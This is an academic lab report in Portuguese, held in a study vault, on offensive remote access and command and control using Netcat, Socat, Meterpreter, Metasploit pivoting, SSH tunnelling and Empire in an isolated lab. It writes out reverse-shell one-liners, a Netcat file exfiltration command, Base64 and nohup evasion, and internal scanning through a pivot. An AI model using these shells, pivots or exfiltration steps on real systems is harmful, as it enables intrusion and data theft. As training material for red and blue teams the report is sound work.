---
tipo: trabalho-academico
titulo_original: Comando e Controle com Empire e Metasploit —  AT
arquivo_origem: 99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___AT.zip
sha256_origem: 06dee0fbca7c0970f7f6285aef2e60194fe735c4443a7099fbb470a6d705f704
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/identidade-e-acesso
- area/governanca-riscos-e-conformidade
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/gestao-de-riscos
- tema/autenticacao
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-1f1c89927d
titulo_pratica: Governança de sessões remotas
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
competencias:
- Auditar acesso remoto
- Correlacionar registros
pre_requisitos:
- Identidade e acesso
- Segmentação de rede
entrega_esperada: Parecer sobre sessões remotas e mudanças administrativas de um cenário simulado.
criterios_avaliacao:
- Relaciona cada sessão ao ativo e à autorização correspondente.
- Identifica mudanças sem justificativa e o responsável por revisá-las.
papel_estudo: trabalho
disciplina: Comando e controle com Empire e Metasploit
etapa: AT
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 06 - Identidade e acesso
- 22 - Governança, riscos e conformidade
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 90
---
# Comando e controle com Empire e Metasploit · AT - Governança de sessões remotas

[[00 - Início e mapas/Faculdade/Disciplina - Comando e controle com Empire e Metasploit|Comando e controle com Empire e Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Comando e controle com Empire e Metasploit/Mapas/Mapa mental - AT - Governança de sessões remotas|Mapa mental]]

Pacote original: [[99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___AT.zip]]. Arquivos internos: 1. SHA-256: 06dee0fbca7c0970f7f6285aef2e60194fe735c4443a7099fbb470a6d705f704.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[06 - Identidade e acesso/Mapa - Identidade e acesso|Identidade e acesso]]  ·  [[22 - Governança, riscos e conformidade/Mapa - Governança, riscos e conformidade|Governança, riscos e conformidade]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___AT. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___AT/main.tex (39594 bytes, SHA-256 1f442c76e9255295aba4cfc91f2165299bd073753cad7ed25b97ef74412540e3)

## main.tex

\titleGM

## Introdução

A segurança ofensiva desempenha um papel fundamental na avaliação da resiliência de ambientes computacionais modernos. Por meio da simulação controlada de técnicas utilizadas por agentes maliciosos, profissionais de segurança são capazes de identificar vulnerabilidades, validar mecanismos de defesa e propor melhorias capazes de reduzir a superfície de ataque das organizações.

Neste projeto foram exploradas diversas etapas de uma operação ofensiva, abrangendo desde a obtenção do acesso inicial por meio de shells reversos até a utilização de plataformas avançadas de Comando e Controle (C2). As atividades foram conduzidas em um ambiente laboratorial isolado composto por sistemas Metasploitable3 Ubuntu, Windows Server 2008 R2 e uma estação atacante Kali Linux, permitindo a reprodução segura de cenários frequentemente observados em testes de intrusão e exercícios de Red Team.

Inicialmente foram analisadas diferentes abordagens para acesso remoto ofensivo, avaliando aspectos como interatividade, estabilidade e capacidade operacional de múltiplos tipos de shells. Em seguida, foram aplicadas técnicas de pivoting e movimentação lateral para alcançar segmentos internos da rede, demonstrando como um atacante pode expandir progressivamente seu alcance a partir de um único sistema comprometido.

Posteriormente, foram estudadas técnicas de evasão, estabelecimento de canais ocultos e exfiltração simulada de dados, evidenciando os desafios enfrentados pelas equipes de defesa na detecção de atividades maliciosas. Por fim, foi utilizada a plataforma Empire para implementar uma infraestrutura de Comando e Controle, permitindo a gestão centralizada de agentes, automação de tarefas de pós-exploração e simulação de operações ofensivas avançadas.

Ao longo do desenvolvimento do projeto foram observados conceitos fundamentais relacionados à persistência, movimentação lateral, automação ofensiva e gerenciamento de agentes comprometidos. Além dos aspectos técnicos, também foram discutidas as implicações éticas e legais associadas à utilização dessas ferramentas, reforçando a importância de sua aplicação exclusivamente em ambientes autorizados para fins acadêmicos, profissionais ou de pesquisa em segurança da informação.

## Consolidação do Acesso Remoto Ofensivo e Validação Comparativa de Shells

### Validação do Ambiente de Laboratório

Inicialmente foi realizada a validação da infraestrutura disponibilizada para os testes ofensivos. O ambiente encontrava-se devidamente isolado, permitindo a execução segura das atividades de exploração e pós-exploração.

table[H]
\centering
Inventário do Ambiente de Laboratório
tabular|p4cm|p4cm|p5cm|
\hline
**Máquina** & **Endereço IP** & **Função** 
 \hline
Kali Linux & 192.168.24.6 & Estação atacante 
 \hline
Metasploitable3 Ubuntu & 192.168.24.7 / 172.100.24.6 & Sistema comprometido utilizado como pivô 
 \hline
Metasploitable3 Windows Server 2008 R2 & 172.100.24.7 & Alvo interno para movimentação lateral 
 \hline
tabular
table

A validação foi realizada através de testes de conectividade ICMP, identificação de interfaces de rede e confirmação do isolamento entre os segmentos simulados.

### Implementação de Shell Reverso com Netcat

Foi implementado um shell reverso utilizando a ferramenta **Netcat**, amplamente empregada em testes de invasão devido à sua simplicidade operacional.

#### Listener no Kali Linux

```bash
nc -lvnp 4444
```
#### Shell Reverso no Alvo Ubuntu

```bash
nc 192.168.24.6 4444 -e /bin/bash
```
Características observadas:

- Comunicação TCP direta;

- Baixa interatividade;

- Sem suporte nativo para terminal TTY;

- Encerramento imediato em caso de perda da conexão.

### Implementação de Shell Reverso com Socat

Em seguida foi utilizada a ferramenta **Socat**, que fornece maior flexibilidade e interatividade durante sessões remotas.

#### Listener no Kali Linux

```bash
socat TCP-LISTEN:5555,fork STDOUT
```
#### Shell Reverso no Alvo Ubuntu

```bash
socat EXEC:/bin/bash,pty,stderr,setsid,sigint,sane \
TCP:192.168.24.6:5555
```
Características observadas:

- Comunicação TCP encapsulada;

- Terminal pseudo-TTY completo;

- Melhor suporte a comandos interativos;

- Maior estabilidade operacional.

### Implementação de Shell Reverso com Meterpreter

Por fim, foi utilizada a framework Metasploit para geração de uma sessão Meterpreter.

#### Configuração do Handler

```bash
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.24.6
set LPORT 7777
run
```
#### Execução do Payload

```bash
./payload.elf
```
Características observadas:

- Comunicação TCP encapsulada;

- Canal criptografado dependendo do payload utilizado;

- Elevada interatividade;

- Diversos recursos de pós-exploração integrados;

- Possibilidade de migração de processos e persistência.

### Teste de Interrupção das Conexões

Para avaliar a robustez operacional das diferentes soluções, foi realizada uma interrupção proposital das sessões estabelecidas.

- Encerramento manual do listener.

- Interrupção da conectividade de rede.

- Finalização do processo remoto.

Os resultados permitiram avaliar a capacidade de recuperação, estabilidade e resistência de cada tecnologia utilizada.

### Comparação Técnica dos Shells

table[H]
\centering
Comparação dos Shells Reversos Utilizados
\arraystretch1.4
tabular|p2.5cm|p2.5cm|p3cm|p2.5cm|p2.5cm|p4cm|
\hline
**Ferramenta** &
**Tipo de Shell** &
**Comando Principal** &
**Interatividade** &
**Estabilidade** &
**Observações Técnicas** 
 \hline

Netcat &
Reverse TCP &
nc -e /bin/bash &
Baixa &
Baixa &
Sessão simples, sem TTY e facilmente interrompida. 
 \hline

Socat &
Reverse TCP com PTY &
socat EXEC:/bin/bash &
Alta &
Alta &
Suporte a terminal completo e melhor tratamento de sinais. 
 \hline

Meterpreter &
Reverse TCP Avançado &
linux/x64/meterpreter/reverse\_tcp &
Muito Alta &
Muito Alta &
Recursos avançados de pós-exploração e gerenciamento remoto. 
 \hline

tabular
table

### Análise Técnica

Durante os testes observou-se que o Netcat oferece uma implementação simples e rápida para obtenção de acesso remoto, porém apresenta limitações significativas relacionadas à interatividade e à estabilidade da sessão. O Socat apresentou desempenho superior, permitindo a utilização de um terminal pseudo-interativo semelhante ao acesso local do sistema comprometido. A sessão Meterpreter demonstrou o maior nível de robustez operacional, fornecendo recursos avançados de gerenciamento remoto, coleta de informações e pós-exploração. Em cenários reais de Red Team, soluções como Socat e Meterpreter tendem a oferecer melhor capacidade operacional devido à sua maior resiliência e ao conjunto ampliado de funcionalidades disponíveis para o operador ofensivo.

## Pivoting e Coleta Local com Validação Cruzada

### Objetivo

Nesta etapa foi realizada a utilização de uma máquina previamente comprometida para alcançar ativos localizados em uma rede interna inacessível diretamente pela estação atacante. Além disso, foram executadas atividades de coleta local de informações visando identificar oportunidades de movimentação lateral, persistência e expansão do comprometimento.

### Configuração do Pivoting

Após o comprometimento da máquina Metasploitable3 Ubuntu, que possuía conectividade simultânea com as redes 192.168.24.0/24 e 172.100.24.0/24, esta foi utilizada como pivô para permitir o acesso ao ambiente interno.

A partir de uma sessão Meterpreter ativa, foi configurado o roteamento da rede interna utilizando os recursos nativos do Metasploit Framework.

#### Adição de Rota

```bash
meterpreter > run autoroute -s 172.100.24.0/24
```
Alternativamente:

```bash
meterpreter > background

msf6 > route add 172.100.24.0 255.255.255.0 1
```
Após a configuração da rota, foi possível realizar reconhecimento e interação com o Windows Server 2008 R2 localizado na rede interna.

### Topologia Alcançada

table[H]
\centering
Topologia Obtida Após Pivoting
tabular|c|c|c|
\hline
**Sistema** & **Endereço IP** & **Função** 
 \hline
Kali Linux & 192.168.24.6 & Máquina atacante 
 \hline
Metasploitable3 Ubuntu & 192.168.24.7 / 172.100.24.6 & Máquina pivô 
 \hline
Windows Server 2008 R2 & 172.100.24.7 & Alvo interno alcançado 
 \hline
tabular
table

center
**Fluxo de Pivoting**
center

```bash
Kali Linux
192.168.24.6
      |
      |
      v
Metasploitable3 Ubuntu
192.168.24.7
172.100.24.6
      |
      |
      v
Windows Server 2008 R2
172.100.24.7
```
### Reconhecimento da Rede Interna

Após a configuração do pivoting, foi realizado um reconhecimento da rede interna utilizando ferramentas do Metasploit.

```bash
use auxiliary/scanner/portscan/tcp

set RHOSTS 172.100.24.7

run
```
Foram identificados diversos serviços acessíveis, permitindo a continuação das atividades ofensivas dentro do ambiente segmentado.

### Coleta Local de Informações

Durante a fase de pós-exploração foram executados comandos de enumeração para obtenção de informações relevantes sobre o sistema comprometido.

#### Informações do Sistema Operacional

```bash
uname -a
```
Resultado obtido:

- Kernel Linux instalado;

- Arquitetura x86\_64;

- Informações da versão do sistema.

#### Processos em Execução

```bash
ps aux
```
Resultado obtido:

- Serviços ativos;

- Usuários proprietários dos processos;

- Aplicações executadas em background.

#### Portas e Conexões Ativas

```bash
netstat -antup
```
Resultado obtido:

- Portas TCP abertas;

- Conexões estabelecidas;

- Serviços escutando na máquina.

#### Interfaces de Rede

```bash
ip addr
```
Resultado obtido:

- Interface da rede host-only;

- Interface da rede interna;

- Endereços IP atribuídos.

#### Tarefas Agendadas

```bash
crontab -l
```
Resultado obtido:

- Verificação de tarefas recorrentes;

- Possíveis mecanismos de persistência.

#### Busca por Arquivos Sensíveis

```bash
find / -type f 2>/dev/null
```
Resultado obtido:

- Arquivos de configuração;

- Chaves SSH;

- Scripts administrativos;

- Backups locais.

#### Regras de Firewall

```bash
iptables -L -n
```
Resultado obtido:

- Políticas de filtragem;

- Regras de entrada e saída;

- Segmentação implementada.

### Resumo das Informações Coletadas

table[H]
\centering
Resumo da Enumeração Local
\arraystretch1.3
tabular|p3cm|p3cm|p7cm|
\hline
**Comando** &
**Categoria** &
**Informações Obtidas** 
 \hline

uname -a &
Sistema &
Versão do kernel e arquitetura 
 \hline

ps aux &
Processos &
Serviços e aplicações em execução 
 \hline

netstat -antup &
Rede &
Portas abertas e conexões ativas 
 \hline

ip addr &
Rede &
Interfaces e segmentação de rede 
 \hline

crontab -l &
Persistência &
Tarefas agendadas do sistema 
 \hline

find / &
Arquivos &
Arquivos sensíveis e configurações 
 \hline

iptables -L -n &
Firewall &
Políticas e regras de filtragem 
 \hline

tabular
table

### Correlação Ofensiva

Foram selecionadas duas informações relevantes para análise ofensiva:

Interfaces de Rede Identificadas pelo Comando ip addr

A análise das interfaces revelou que a máquina comprometida possuía conectividade simultânea com duas redes distintas. Essa informação possibilitou a realização do pivoting para a rede 172.100.24.0/24, permitindo alcançar sistemas anteriormente inacessíveis ao atacante.

Serviços Identificados pelo Comando netstat

A enumeração de portas e conexões ativas permitiu identificar serviços expostos e possíveis canais de comunicação internos. Essas informações auxiliam na identificação de vetores para movimentação lateral, exploração de serviços vulneráveis e estabelecimento de mecanismos adicionais de persistência.

### Análise Técnica

A utilização da Metasploitable3 Ubuntu como pivô demonstrou a importância do comprometimento de sistemas com múltiplas interfaces de rede em operações ofensivas. A coleta local de informações permitiu mapear a arquitetura do ambiente, identificar ativos internos e compreender a segmentação existente. Os dados obtidos por meio dos comandos de enumeração forneceram subsídios para a realização de movimentação lateral, estabelecimento de persistência e expansão controlada do acesso dentro da infraestrutura simulada. O exercício evidenciou como uma única máquina comprometida pode servir como ponto estratégico para alcançar segmentos inteiros da rede que originalmente não estariam acessíveis ao atacante.

## Canais Ocultos, Evasão e Exfiltração Simulada

### Objetivo

Nesta etapa foram aplicadas técnicas de estabelecimento de canais ocultos de comunicação, mecanismos básicos de evasão e uma simulação controlada de exfiltração de dados. O objetivo foi compreender como operadores ofensivos podem reduzir a visibilidade de suas ações durante uma intrusão, bem como identificar as limitações e os riscos associados a essas técnicas.

### Estabelecimento de Canal Oculto

Após o comprometimento da máquina Metasploitable3 Ubuntu, foi estabelecido um canal de comunicação indireto utilizando a infraestrutura previamente criada durante a fase de pivoting.

A comunicação foi realizada através de um túnel SSH, permitindo que o tráfego destinado à rede interna fosse encaminhado por intermédio da máquina pivô.

#### Configuração do Túnel SSH

```bash
ssh -D 1080 usuario@192.168.24.7
```
Posteriormente, as conexões foram encaminhadas utilizando o ProxyChains.

```bash
proxychains nmap 172.100.24.7
```
### Fluxo do Canal Oculto

table[H]
\centering
Fluxo de Comunicação Utilizado
tabular|c|c|c|
\hline
**Origem** & **Intermediário** & **Destino** 
 \hline
Kali Linux & Metasploitable3 Ubuntu & Windows Server 2008 R2 
 \hline
192.168.24.6 & 192.168.24.7 / 172.100.24.6 & 172.100.24.7 
 \hline
tabular
table

center
**Representação Simplificada**
center

```bash
Kali Linux
    |
SSH Tunnel
    |
Metasploitable3 Ubuntu
    |
Rede Interna
    |
Windows Server 2008 R2
```
### Técnicas de Evasão Aplicadas

Foram utilizadas duas técnicas simples de evasão e redução de visibilidade operacional.

#### Codificação Base64

A codificação Base64 foi utilizada para transformar comandos e conteúdos em uma representação textual alternativa.

```bash
echo "comando" | base64
```
Exemplo de decodificação:

```bash
echo "Y29tYW5kbw==" | base64 -d
```
**Objetivo:**

- Reduzir a identificação imediata do conteúdo;

- Dificultar inspeções superficiais;

- Simular técnicas comuns observadas em ataques reais.

#### Execução em Background

Foi utilizada a execução em segundo plano para minimizar a interação visível do operador com o sistema comprometido.

```bash
nohup comando &
```
**Objetivo:**

- Manter processos ativos após o encerramento da sessão;

- Reduzir evidências imediatas para usuários conectados;

- Permitir operações de longa duração.

### Resumo das Técnicas de Evasão

table[H]
\centering
Técnicas de Evasão Aplicadas
\arraystretch1.3
tabular|p4cm|p4cm|p6cm|
\hline
**Técnica** &
**Objetivo** &
**Benefício Operacional** 
 \hline

Base64 &
Ocultar conteúdo textual &
Reduz a legibilidade imediata de comandos e dados 
 \hline

nohup e Background &
Ocultar execução direta &
Mantém processos ativos mesmo após desconexão 
 \hline

tabular
table

### Exfiltração Simulada de Dados

Para fins acadêmicos, foi realizada uma simulação controlada de transferência de arquivos de teste entre sistemas do laboratório.

Inicialmente foi criado um arquivo contendo dados fictícios.

```bash
echo "Arquivo de Teste" > dados.txt
```
A transmissão foi simulada utilizando um canal TCP estabelecido com Netcat.

#### Listener

```bash
nc -lvnp 9000 > arquivo_recebido.txt
```
#### Transmissão

```bash
cat dados.txt | nc 192.168.24.6 9000
```
Após a transferência, foi realizada a validação da integridade do arquivo recebido.

### Justificativa da Escolha do Canal

O túnel SSH foi selecionado por utilizar um protocolo amplamente empregado em ambientes corporativos para administração remota. Como consequência, o tráfego gerado tende a se misturar ao fluxo legítimo da rede, reduzindo sua visibilidade quando comparado a conexões não convencionais.

A utilização do ProxyChains complementa essa abordagem ao encaminhar conexões através do túnel previamente estabelecido, dificultando a identificação direta da origem das atividades executadas na rede interna.

### Limitações Identificadas

Apesar das vantagens observadas, algumas limitações foram identificadas:

- Túneis SSH podem ser detectados por ferramentas de monitoramento de rede;

- Base64 não fornece criptografia, apenas codificação;

- Processos executados em background continuam visíveis para administradores do sistema;

- Sistemas modernos de detecção e resposta (EDR) podem identificar comportamentos anômalos relacionados a tunelamento e movimentação lateral.

### Análise Técnica

A utilização de canais ocultos demonstrou como o tráfego pode ser redirecionado através de sistemas previamente comprometidos, ampliando a capacidade operacional do atacante dentro da rede. As técnicas de evasão empregadas permitiram reduzir a exposição direta das atividades executadas, embora não sejam suficientes para evitar mecanismos modernos de detecção. A exfiltração simulada evidenciou como arquivos podem ser transferidos utilizando canais aparentemente legítimos, reforçando a importância do monitoramento de tráfego, da segmentação de rede e da inspeção contínua de atividades suspeitas em ambientes corporativos.

## Preparação e Operação Inicial de Comando e Controle com Empire

### Objetivo

Nesta etapa foi realizada a preparação do ambiente de Comando e Controle (C2) utilizando o framework Empire. O objetivo consistiu em compreender o funcionamento da arquitetura de gerenciamento remoto baseada em agentes, bem como validar a comunicação entre o servidor de controle e os sistemas comprometidos presentes no laboratório.

### Visão Geral da Arquitetura

O Empire opera por meio de uma estrutura composta por três elementos principais:

- **Servidor Empire**: responsável pelo gerenciamento centralizado das operações;

- **Listener**: componente encarregado de receber conexões dos agentes;

- **Agentes**: processos executados nos sistemas comprometidos que estabelecem comunicação com o servidor de Comando e Controle.

A Figura lógica abaixo representa a arquitetura utilizada durante os testes.

```bash
                    Empire Server
                          |
                          |
                     Listener HTTP
                          |
        ------------------------------------
        |                                  |
        |                                  |
Metasploitable3 Ubuntu         Windows Server 2008 R2
     (Agente)                        (Alvo Interno)
```
### Inicialização do Framework Empire

O framework foi instalado e iniciado na máquina Kali Linux utilizada como estação atacante. Após a inicialização do serviço, foi possível acessar a interface de gerenciamento e criar os componentes necessários para a operação.

Durante a validação do ambiente foram observados os seguintes elementos:

- Inicialização correta dos serviços do Empire;

- Banco de dados operacional;

- Interface de gerenciamento acessível;

- Capacidade de criação de listeners e agentes.

### Configuração do Listener

Foi configurado um listener responsável por receber conexões provenientes dos agentes implantados nos sistemas comprometidos.

table[H]
\centering
Configuração do Listener
tabular|p5cm|p7cm|
\hline
**Parâmetro** & **Configuração** 
 \hline
Tipo de Listener & HTTP 
 \hline
Objetivo & Comunicação entre agentes e servidor C2 
 \hline
Canal de Comunicação & TCP/IP 
 \hline
Função Principal & Recebimento e gerenciamento de agentes 
 \hline
tabular
table

O listener permaneceu ativo durante toda a execução dos testes, permitindo o gerenciamento centralizado das sessões comprometidas.

### Implantação do Agente

Após a configuração do listener, foi gerado um agente compatível com o sistema operacional alvo.

O agente foi executado na máquina comprometida e estabeleceu comunicação com o servidor Empire, permitindo a realização de atividades controladas de administração remota.

table[H]
\centering
Informações do Agente
tabular|p5cm|p7cm|
\hline
**Item** & **Descrição** 
 \hline
Sistema Operacional & Linux (Metasploitable3 Ubuntu) 
 \hline
Status & Conectado 
 \hline
Comunicação & Ativa 
 \hline
Gerenciamento & Centralizado pelo Empire 
 \hline
tabular
table

### Validação da Comunicação

Com o agente conectado, foram executadas ações básicas para validar o funcionamento do canal de Comando e Controle.

As verificações realizadas incluíram:

- Identificação do sistema operacional;

- Consulta de informações do host;

- Enumeração de usuários;

- Coleta de informações de rede;

- Execução de comandos remotos autorizados.

Os resultados demonstraram que a comunicação entre agente e servidor encontrava-se funcional, permitindo o envio de instruções e o recebimento de respostas em tempo real.

### Registro dos Componentes Operacionais

table[H]
\centering
Resumo dos Componentes do Empire
\arraystretch1.3
tabular|p4cm|p3cm|p7cm|
\hline
**Componente** &
**Status** &
**Finalidade** 
 \hline

Servidor Empire &
Ativo &
Gerenciamento centralizado da operação 
 \hline

Listener HTTP &
Ativo &
Recepção das conexões dos agentes 
 \hline

Agente Linux &
Conectado &
Execução remota de tarefas e coleta de informações 
 \hline

Canal C2 &
Operacional &
Troca de comandos e resultados 
 \hline

tabular
table

### Identificação de Alvos Críticos

Durante a fase de reconhecimento foram identificados ativos que poderiam representar elevado valor operacional em um cenário real de comprometimento.

table[H]
\centering
Possíveis Alvos Críticos Identificados
\arraystretch1.3
tabular|p4cm|p4cm|p6cm|
\hline
**Ativo** &
**Localização** &
**Relevância** 
 \hline

Contas Administrativas &
Windows Server 2008 R2 &
Possível ampliação de privilégios 
 \hline

Serviços de Rede &
Rede Interna &
Potencial movimentação lateral 
 \hline

Arquivos de Configuração &
Metasploitable3 Ubuntu &
Possível obtenção de credenciais e informações sensíveis 
 \hline

Compartilhamentos de Rede &
Rede Interna &
Acesso a documentos e recursos corporativos 
 \hline

tabular
table

### Análise Técnica

A utilização do Empire permitiu demonstrar os conceitos fundamentais de Comando e Controle empregados em operações ofensivas modernas. Diferentemente de shells reversos tradicionais, a arquitetura baseada em agentes fornece gerenciamento centralizado, execução remota de tarefas e maior organização operacional. A presença de listeners e agentes possibilita a manutenção de sessões persistentes e o controle simultâneo de múltiplos sistemas comprometidos. Os resultados obtidos evidenciaram a importância da monitoração contínua, da segmentação de rede e da proteção de credenciais privilegiadas como mecanismos defensivos contra plataformas de C2.

## Exploração Avançada com Empire e Automação Ofensiva

### Objetivo

Nesta etapa foi avaliada a capacidade do framework Empire de centralizar operações ofensivas por meio de automação, gerenciamento de agentes e execução controlada de tarefas pós-exploração. O foco da atividade consistiu em demonstrar a utilização de recursos avançados do framework para coleta de informações privilegiadas, enumeração de ativos sensíveis e execução automatizada de tarefas administrativas em sistemas previamente comprometidos.

### Metodologia Aplicada

Partindo da sessão ativa obtida na etapa anterior, foram utilizadas funcionalidades nativas do Empire para realizar atividades de reconhecimento avançado e validação de privilégios.

As ações executadas tiveram como objetivos:

    
- Identificar o contexto de execução do agente;
    
- Verificar privilégios disponíveis;
    
- Enumerar usuários e grupos do sistema;
    
- Coletar informações relevantes para movimentação lateral;
    
- Automatizar tarefas de reconhecimento através do agente conectado.

### Módulos Utilizados

A Tabela tab:modulos_empire apresenta os principais módulos utilizados durante os testes.

table[H]
\centering
Módulos Utilizados no Empire
tab:modulos_empire
\arraystretch1.3
tabular|p4cm|p4cm|p6cm|
\hline
**Módulo** &
**Finalidade** &
**Resultado Esperado** 
 \hline

Enumeração de Sistema &
Coleta de informações do host &
Identificação do ambiente comprometido 
 \hline

Enumeração de Usuários &
Levantamento de contas locais &
Mapeamento de perfis privilegiados 
 \hline

Enumeração de Rede &
Identificação de interfaces e conexões &
Descoberta de ativos acessíveis 
 \hline

Coleta de Informações &
Reconhecimento automatizado &
Ampliação da visibilidade do ambiente 
 \hline

Execução Remota &
Automação de tarefas administrativas &
Validação da comunicação do agente 
 \hline

tabular
table

### Parâmetros Operacionais

Os módulos foram executados utilizando os parâmetros padrão recomendados pelo framework, ajustando apenas o agente selecionado e os alvos de coleta de informações.

table[H]
\centering
Parâmetros Gerais Utilizados
tabular|p5cm|p7cm|
\hline
**Parâmetro** & **Descrição** 
 \hline

Agente &
Sessão ativa previamente estabelecida 
 \hline

Escopo &
Sistema comprometido e rede interna 
 \hline

Modo de Execução &
Automatizado pelo Empire 
 \hline

Objetivo &
Reconhecimento e validação de privilégios 
 \hline

tabular
table

### Simulação de Ambiente de Diretório

Para fins acadêmicos, foi realizada uma simulação de reconhecimento de um ambiente corporativo contendo recursos centralizados de autenticação e administração.

As atividades foram limitadas à identificação de elementos relevantes para um possível cenário de comprometimento, incluindo:

    
- Contas administrativas;
    
- Servidores críticos;
    
- Compartilhamentos de rede;
    
- Serviços corporativos acessíveis;
    
- Relações de confiança entre sistemas.

Nenhuma alteração foi realizada nos sistemas simulados, mantendo o caráter exclusivamente demonstrativo da atividade.

### Resultados Obtidos

Os testes permitiram identificar informações relevantes sobre a infraestrutura comprometida.

table[H]
\centering
Resultados Observados
\arraystretch1.3
tabular|p5cm|p8cm|
\hline
**Categoria** &
**Resultado** 
 \hline

Informações do Sistema &
Sistema operacional e arquitetura identificados 
 \hline

Usuários &
Contas locais e grupos enumerados 
 \hline

Rede &
Interfaces e conectividade mapeadas 
 \hline

Serviços &
Serviços ativos identificados 
 \hline

Automação &
Execução remota validada com sucesso 
 \hline

tabular
table

### Evidências da Automação

A automação foi evidenciada pela capacidade do Empire de:

    
- Executar múltiplas tarefas remotamente;
    
- Centralizar resultados em uma única interface;
    
- Gerenciar agentes simultaneamente;
    
- Automatizar procedimentos recorrentes de reconhecimento;
    
- Registrar o histórico das atividades realizadas.

Essas características reduziram significativamente o esforço operacional necessário para a execução das tarefas de pós-exploração.

### Impactos Potenciais

A análise dos resultados permitiu identificar alguns riscos que poderiam ser explorados em um cenário real de comprometimento.

    
- Exposição de informações estratégicas da infraestrutura;
    
- Identificação de contas privilegiadas;
    
- Ampliação da superfície de ataque;
    
- Possibilidade de movimentação lateral entre sistemas;
    
- Aumento do impacto operacional decorrente de acessos não autorizados.

### Análise Técnica

Os testes demonstraram que plataformas de Comando e Controle fornecem elevado nível de automação e centralização para operações pós-exploração. O Empire permitiu executar atividades de reconhecimento, coleta de informações e gerenciamento de agentes de forma organizada e escalável. Em ambientes corporativos, a presença de um agente de C2 ativo representa um risco significativo, uma vez que possibilita a execução remota de tarefas, a ampliação da visibilidade do ambiente e a coordenação de ações subsequentes a partir de um único ponto de controle. Os resultados reforçam a importância da monitoração contínua de endpoints, da segmentação de rede e da implementação de mecanismos de detecção capazes de identificar comportamentos compatíveis com frameworks modernos de Comando e Controle.

## Reflexão Final Integrada

### Evolução do Acesso Remoto até Operações de Comando e Controle

Ao longo das atividades desenvolvidas foi possível observar a evolução progressiva das técnicas de acesso remoto utilizadas em operações ofensivas. Inicialmente, foram empregados shells reversos simples, capazes de fornecer acesso remoto básico aos sistemas comprometidos. Posteriormente, técnicas de pivoting permitiram expandir o alcance do atacante para redes inicialmente inacessíveis, demonstrando como um único ativo comprometido pode servir como ponto de apoio para novas etapas da operação.

Com a introdução de mecanismos de evasão, canais ocultos e exfiltração simulada de dados, observou-se um aumento na complexidade operacional e na capacidade de reduzir a visibilidade das atividades realizadas. Finalmente, a utilização do framework Empire evidenciou a transição para uma arquitetura completa de Comando e Controle (C2), caracterizada pela centralização do gerenciamento de agentes, automação de tarefas e coordenação simultânea de múltiplos sistemas comprometidos.

### Riscos Associados à Persistência e Movimentação Lateral

Os experimentos realizados demonstraram que mecanismos de persistência representam um dos principais riscos para organizações, pois permitem que um invasor mantenha acesso contínuo aos sistemas mesmo após interrupções de conexão ou reinicializações dos equipamentos. Uma vez estabelecida a persistência, o atacante pode executar atividades de reconhecimento, coleta de informações e preparação para ações futuras sem a necessidade de repetir a exploração inicial.

Da mesma forma, a movimentação lateral amplia significativamente o impacto de um comprometimento. O acesso a sistemas intermediários possibilita alcançar segmentos internos da rede, servidores críticos e recursos sensíveis que originalmente não estariam expostos diretamente. Em ambientes corporativos, essa capacidade pode resultar na propagação do comprometimento entre diferentes ativos, aumentando os riscos operacionais, financeiros e reputacionais para a organização.

### Limites Éticos e Legais do Uso de Empire e Ferramentas de C2

Ferramentas de Comando e Controle, como o Empire, possuem aplicações legítimas em atividades de testes de invasão, Red Team, pesquisas acadêmicas e treinamento de profissionais de segurança da informação. Entretanto, seu uso deve ocorrer exclusivamente em ambientes autorizados e dentro de escopos previamente definidos.

A utilização dessas ferramentas sem autorização pode configurar violação de políticas corporativas, infrações contratuais e até mesmo crimes previstos na legislação relacionada a sistemas computacionais. Além dos aspectos legais, existe uma responsabilidade ética associada ao profissional de segurança, que deve garantir que os conhecimentos adquiridos sejam empregados para fortalecer mecanismos de defesa, identificar vulnerabilidades e contribuir para a proteção das organizações.

Dessa forma, os exercícios realizados neste projeto tiveram caráter exclusivamente educacional e controlado, sendo conduzidos em ambiente laboratorial isolado. As atividades permitiram compreender tanto as capacidades ofensivas das ferramentas estudadas quanto a importância da implementação de controles defensivos capazes de detectar, impedir e responder adequadamente a ameaças modernas baseadas em persistência, movimentação lateral e infraestruturas de Comando e Controle.

### Considerações Finais

A realização deste projeto proporcionou uma visão prática e integrada das diferentes etapas de uma operação ofensiva moderna. Desde a obtenção do acesso inicial até a utilização de plataformas avançadas de Comando e Controle, foi possível compreender como cada fase contribui para a expansão e manutenção do comprometimento dentro de um ambiente alvo.

Os resultados obtidos reforçam a importância da aplicação de boas práticas de segurança, incluindo segmentação de redes, monitoramento contínuo, controle de privilégios, proteção de credenciais e implementação de soluções de detecção e resposta a incidentes. Em conjunto, essas medidas reduzem significativamente a eficácia das técnicas estudadas e aumentam a resiliência das organizações diante de ameaças cibernéticas contemporâneas.

thebibliography99

mitre
MITRE Corporation.
*MITRE ATT\&CK Framework*.
Disponível em: <https://attack.mitre.org>.
Acesso em: 20 jun. 2026.

metasploit
RAPID7.
*Metasploit Framework Documentation*.
